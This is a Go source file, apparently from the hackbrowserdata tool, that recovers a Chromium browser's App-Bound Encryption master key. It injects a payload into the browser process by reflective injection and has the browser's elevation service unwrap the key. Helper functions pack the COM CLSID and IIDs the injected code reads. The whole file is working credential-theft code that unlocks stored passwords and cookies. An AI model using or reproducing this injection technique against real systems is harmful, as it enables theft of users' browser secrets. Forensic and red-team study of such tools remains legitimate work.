//go:build windows

package abe

import (
	"encoding/base64"
	"encoding/binary"
	"fmt"

	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/injector"
	"github.com/moond4rk/hackbrowserdata/internal/abe/native/bootstrap"
	"github.com/moond4rk/hackbrowserdata/internal/abe/payload"
	"github.com/moond4rk/hackbrowserdata/internal/log"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

// DecryptKey asks installation's elevation service to unwrap encryptedKey by injecting the payload into the browser.
func DecryptKey(encryptedKey []byte, installation *Installation) ([]byte, error) {
	packedElevator, err := packElevator(installation.Elevator)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	pl, err := payload.Get()
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	exePath, err := winapi.ExecutablePath(installation.ExecutableName, installation.ExecutablePaths)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	env := map[string]string{
		bootstrap.EnvEncB64: base64.StdEncoding.EncodeToString(encryptedKey),
		bootstrap.EnvIDs:    base64.StdEncoding.EncodeToString(packedElevator),
	}

	key, err := injector.Inject(exePath, pl, env)
	if err != nil {
		return nil, fmt.Errorf("abe: inject into %s: %w", exePath, err)
	}
	log.Debugf("abe: retrieved %s master key via reflective injection", installation.ExecutableName)
	return key, nil
}

// packElevator writes the HBD_ABE_IDS blob abe_extractor.c's ParseElevator reads, at the offsets bootstrap_layout.h fixes.
func packElevator(e Elevator) ([]byte, error) {
	clsid, err := windows.GUIDFromString(e.CLSID)
	if err != nil {
		return nil, fmt.Errorf("elevator CLSID %q: %w", e.CLSID, err)
	}
	if len(e.IIDs) == 0 || len(e.IIDs) > bootstrap.MaxIIDs {
		return nil, fmt.Errorf("elevator %q has %d IIDs, want 1 to %d", e.CLSID, len(e.IIDs), bootstrap.MaxIIDs)
	}

	blob := make([]byte, bootstrap.ElevatorClsidOffset+bootstrap.GUIDSize+len(e.IIDs)*bootstrap.GUIDSize)
	blob[bootstrap.ElevatorSlotOffset] = e.Slot
	blob[bootstrap.ElevatorCountOffset] = byte(len(e.IIDs))
	copy(blob[bootstrap.ElevatorClsidOffset:], guidBytes(clsid))
	for i, s := range e.IIDs {
		iid, err := windows.GUIDFromString(s)
		if err != nil {
			return nil, fmt.Errorf("elevator IID %q: %w", s, err)
		}
		copy(blob[bootstrap.ElevatorIIDsOffset+i*bootstrap.GUIDSize:], guidBytes(iid))
	}
	return blob, nil
}

// guidBytes uses the in-memory GUID layout, so the payload copies it straight into a GUID.
func guidBytes(g windows.GUID) []byte {
	b := make([]byte, bootstrap.GUIDSize)
	binary.LittleEndian.PutUint32(b[0:], g.Data1)
	binary.LittleEndian.PutUint16(b[4:], g.Data2)
	binary.LittleEndian.PutUint16(b[6:], g.Data3)
	copy(b[8:], g.Data4[:])
	return b
}
